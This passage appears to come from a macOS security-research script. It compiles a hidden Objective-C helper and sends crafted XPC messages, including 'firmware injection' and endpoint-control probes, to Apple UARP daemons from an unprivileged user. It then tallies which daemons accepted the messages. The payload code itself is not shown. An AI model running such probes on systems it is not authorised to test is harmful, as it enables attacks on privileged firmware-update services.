        (["sw_vers", "-productVersion"], "os_version"),
        (["hostname"], "hostname"),
        (["sysctl", "-n", "hw.model"], "hw_model"),
    ]:
        rc, out, _ = run(cmd, timeout=5.0)
        info[key] = out.strip() if rc == 0 else "unknown"
    return info


def parse_output(stdout: str) -> list[ProbeResult]:
    results: list[ProbeResult] = []
    for line in stdout.splitlines():
        if line.startswith("---"):
            continue
        parts = line.split("|", 5)
        if len(parts) < 6:
            continue
        svc, phase, test_id, result, elapsed_str, detail = parts
        try:
            elapsed = float(elapsed_str)
        except ValueError:
            elapsed = 0.0
        results.append(ProbeResult(
            service=svc.strip(),
            phase=phase.strip(),
            test_id=test_id.strip(),
            result=result.strip(),
            elapsed_ms=elapsed,
            detail=detail.strip(),
        ))
    return results


def build_summary(results: list[ProbeResult]) -> dict:
    delivered = [r for r in results if r.result == "DELIVERED"]
    xpc_errors = [r for r in results if r.result == "XPC_ERROR"]
    replies = [r for r in results if r.result == "REPLY_RECEIVED"]
    dropped = [r for r in results if r.result == "DROPPED_FAST"]
    timeouts = [r for r in results if r.result == "TIMEOUT_ALIVE"]

    findings: list[str] = []

    for r in replies:
        findings.append(
            f"REPLY_RECEIVED [{r.service} / {r.phase} / {r.test_id}]: "
            f"{r.detail[:100]}"
        )

    for r in xpc_errors:
        findings.append(
            f"XPC_ERROR (dispatched) [{r.service} / {r.test_id}]: "
            f"{r.detail[:80]}"
        )

    # Group delivered by phase
    phases_with_delivery: set[str] = set()
    for r in delivered:
        phases_with_delivery.add(r.phase)

    if "P1_personalization" in phases_with_delivery:
        p1 = [r for r in delivered if r.phase == "P1_personalization"]
        by_svc: dict[str, list[str]] = {}
        for r in p1:
            by_svc.setdefault(r.service, []).append(r.test_id)
        for svc, tests in by_svc.items():
            findings.append(
                f"PERSONALIZATION DELIVERED to {svc}: {', '.join(tests)}"
            )

    if "P2_disconnect" in phases_with_delivery:
        p2 = [r for r in delivered if r.phase == "P2_disconnect"]
        findings.append(
            f"accessoryDisconnected DELIVERED: "
            f"{', '.join(r.test_id for r in p2)}"
        )

    if "P3_fw_inject" in phases_with_delivery:
        p3 = [r for r in delivered if r.phase == "P3_fw_inject"]
        findings.append(
            f"FIRMWARE INJECTION DELIVERED: "
            f"{', '.join(r.test_id for r in p3)}"
        )

    if "P4_ep_ctrl" in phases_with_delivery:
        findings.append("ENDPOINT CONTROL METHODS DELIVERED from uid=501")

    if "P5_client_svc" in phases_with_delivery:
        p5 = [r for r in delivered if r.phase == "P5_client_svc"]
        findings.append(
            f"defaultClient AUServiceProtocol DELIVERED: "
            f"{', '.join(r.test_id for r in p5)}"
        )

    if timeouts:
        for r in timeouts:
            findings.append(
                f"TIMEOUT_ALIVE (reply pending?) "
                f"[{r.service} / {r.test_id}]"
            )

    return {
        "total_results": len(results),
        "delivered": len(delivered),
        "xpc_error": len(xpc_errors),
        "reply_received": len(replies),
        "dropped_fast": len(dropped),
        "timeout_alive": len(timeouts),
        "priority_findings": findings,
    }


# ---------------------------------------------------------------------------
# Report
# ---------------------------------------------------------------------------

def write_reports(report: ProbeReport, out_dir: Path) -> tuple[Path, Path]:
    ts = datetime.now().strftime(TIMESTAMP_FORMAT)
    txt_path  = out_dir / f"uarp_personalization_probe_{ts}.txt"
    json_path = out_dir / f"uarp_personalization_probe_{ts}.json"

    sep = "=" * 70
    lines = [
        f"UARP Personalization Injection Probe  v{report.script_version}",
        f"Timestamp:   {report.timestamp}",
        f"Host:        {report.hostname}",
        f"OS:          {report.os_version}  ({report.hw_model})",
        f"uid/euid:    {report.uid}/{report.euid}",
        "",
    ]

    # Group by phase
    from collections import defaultdict
    by_phase: dict[str, list[ProbeResult]] = defaultdict(list)
    for r in report.results:
        by_phase[r.phase].append(r)

    phase_labels = {
        "P1_personalization": "Phase 1 — personalizationRequest Structured Payloads",
        "P2_disconnect":      "Phase 2 — accessoryDisconnected Crafted Objects",
        "P3_fw_inject":       "Phase 3 — didFind Firmware Injection",
        "P4_ep_ctrl":         "Phase 4 — endpoint.control Protocol Probe",
        "P5_client_svc":      "Phase 5 — defaultClient AUServiceProtocol",
    }

    for phase_key in ("P1_personalization", "P2_disconnect",
                      "P3_fw_inject", "P4_ep_ctrl", "P5_client_svc"):
        phase_results = by_phase.get(phase_key, [])
        if not phase_results:
            continue
        lines += ["", sep, phase_labels.get(phase_key, phase_key), sep]

        # Group by service within phase
        by_svc: dict[str, list[ProbeResult]] = defaultdict(list)
        for r in phase_results:
            by_svc[r.service].append(r)

        for svc, svc_results in by_svc.items():
            lines.append(f"\n  [{svc}]")
            for r in svc_results:
                indicator = {
                    "DELIVERED":      "DELIVERED   <- method accepted",
                    "XPC_ERROR":      "XPC_ERROR   <- dispatched, error returned",
                    "REPLY_RECEIVED": "REPLY       <- daemon responded",
                    "DROPPED_FAST":   "DROPPED     <- auth on first message",
                    "TIMEOUT_ALIVE":  "TIMEOUT     <- no reply, alive",
                    "EXCEPTION":      "EXCEPTION",
                    "AUTH_GATE":      "AUTH_GATE",
                    "NO_SERVICE":     "NO_SERVICE",
                    "OPEN":           "OPEN",
                }.get(r.result, r.result)
                lines.append(
                    f"    {r.test_id:40s}  {indicator:40s}  "
                    f"{r.elapsed_ms:6.0f}ms"
                )
                if r.detail and r.detail not in (
                    "OPEN", "alive with AUServiceProtocol interface",
                    "alive with UARPEndpointControllerProtocol interface",
                ):
                    lines.append(f"      {r.detail[:120]}")

    lines += ["", sep, "SUMMARY", sep]
    s = report.summary
    lines.append(f"  DELIVERED:       {s.get('delivered', 0)}")
    lines.append(f"  XPC_ERROR:       {s.get('xpc_error', 0)}")
    lines.append(f"  REPLY_RECEIVED:  {s.get('reply_received', 0)}")
    lines.append(f"  DROPPED_FAST:    {s.get('dropped_fast', 0)}")
    lines.append(f"  TIMEOUT_ALIVE:   {s.get('timeout_alive', 0)}")
    lines.append("")

    findings = s.get("priority_findings", [])
    if findings:
        lines.append("  PRIORITY FINDINGS:")
        for f_ in findings:
            lines.append(f"    * {f_}")
    else:
        lines.append("  No high-value results.")

    txt_path.write_text("\n".join(lines), encoding="utf-8")
    json_path.write_text(
        json.dumps(asdict(report), indent=2, default=str), encoding="utf-8"
    )
    return txt_path, json_path


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="UARP personalization injection probe",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    p.add_argument("--verbose", "-v", action="store_true")
    p.add_argument("--settle", type=float, default=SETTLE_SECONDS,
                   metavar="SECONDS")
    p.add_argument("--timeout", type=float, default=TIMEOUT_SECONDS,
                   metavar="SECONDS")
    p.add_argument("--output-dir", type=Path, default=OUTPUT_DIR)
    return p.parse_args()


def main() -> int:
    args = parse_args()
    v = args.verbose

    print(f"\n{'=' * 70}")
    print(f"  UARP Personalization Injection Probe  v{SCRIPT_VERSION}")
    print(f"  uid={os.getuid()}  euid={os.geteuid()}"
          f"  settle={args.settle}s  timeout={args.timeout}s")
    print(f"{'=' * 70}\n")

    si = sysinfo()
    log(f"Host:   {si['hostname']}")
    log(f"OS:     {si['os_version']}")
    log(f"Model:  {si['hw_model']}")

    report = ProbeReport(
        timestamp=datetime.now().isoformat(),
        hostname=si["hostname"],
        os_version=si["os_version"],
        hw_model=si["hw_model"],
        uid=os.getuid(),
        euid=os.geteuid(),
    )

    # Compile
    with tempfile.NamedTemporaryFile(suffix="_personalization_probe",
                                     delete=False) as f:
        helper_path = f.name

    log("  Compiling personalization injection helper...")
    ok, err = compile_helper(OBJC_SOURCE, helper_path)
    if not ok:
        log(f"  COMPILE ERROR:\n{err}")
        try:
            os.unlink(helper_path)
        except OSError:
            pass
        return 1
    log("  Compiled OK.\n")

    settle_ms  = int(args.settle  * 1000)
    timeout_ms = int(args.timeout * 1000)

    # Estimate
    # 5 phases: P1(5 tests * 2 svcs) + P2(4*2) + P3(5*2) + P4(3*2) + P5(3*1)
    n_sends = (5 * 2) + (4 * 2) + (5 * 2) + (3 * 2) + 3
    wall_est = n_sends * (args.settle + 0.3) + 30
    log(f"  Estimated wall-clock: ~{wall_est:.0f}s")
    log(f"  Running 5 phases across {n_sends} test sends...\n")

    phase_labels = {
        "P1_personalization": "Phase 1 — personalizationRequest payloads",
        "P2_disconnect":      "Phase 2 — accessoryDisconnected objects",
        "P3_fw_inject":       "Phase 3 — didFind firmware injection",
        "P4_ep_ctrl":         "Phase 4 — endpoint.control protocol",
        "P5_client_svc":      "Phase 5 — defaultClient AUServiceProtocol",
    }

    run_timeout = wall_est + 60.0
    rc, stdout, stderr = run(
        [helper_path,
         str(settle_ms), str(timeout_ms),
         TARGET_OBSERVER, TARGET_MAU, TARGET_CLIENT,
         TARGET_EP_CONTROL, TARGET_EP_XPORT],
        timeout=run_timeout,
    )

    if stderr.strip():
        for line in stderr.strip().splitlines():
            log(f"  [helper] {line}", v=True, verbose=v)

    # Parse and display
    report.results = parse_output(stdout)

    from collections import defaultdict
    current_phase: Optional[str] = None
    for r in report.results:
        if r.phase != current_phase:
            current_phase = r.phase
            log(banner(phase_labels.get(r.phase, r.phase)))

        indicator = {
            "DELIVERED":      "DELIVERED   <- accepted by daemon",
            "XPC_ERROR":      "XPC_ERROR   <- dispatched, error returned",
            "REPLY_RECEIVED": "REPLY       <- daemon responded with data",
            "DROPPED_FAST":   "DROPPED     <- auth on first message",
            "TIMEOUT_ALIVE":  "TIMEOUT     <- alive, no reply",
            "EXCEPTION":      "EXCEPTION",
            "OPEN":           "OPEN",
            "AUTH_GATE":      "AUTH_GATE",
        }.get(r.result, r.result)

        log(f"  [{r.service.split('.')[-1]:20s}]  "
            f"{r.test_id:35s}  {indicator}")
        if r.detail and v and r.result not in ("OPEN",):
            log(f"    {r.detail[:120]}")

    try:
        os.unlink(helper_path)
    except OSError:
        pass

    report.summary = build_summary(report.results)

    log(banner("RESULTS SUMMARY"))
    s = report.summary
    log(f"  DELIVERED:       {s.get('delivered', 0)}")
    log(f"  XPC_ERROR:       {s.get('xpc_error', 0)}")
    log(f"  REPLY_RECEIVED:  {s.get('reply_received', 0)}")
    log(f"  DROPPED_FAST:    {s.get('dropped_fast', 0)}")
    log(f"  TIMEOUT_ALIVE:   {s.get('timeout_alive', 0)}")
    log("")
    for finding in s.get("priority_findings", []):
        log(f"  * {finding}")

    args.output_dir.mkdir(parents=True, exist_ok=True)
    txt, jsn = write_reports(report, args.output_dir)
    log(f"\n  Report:  {txt}")
    log(f"  JSON:    {jsn}\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())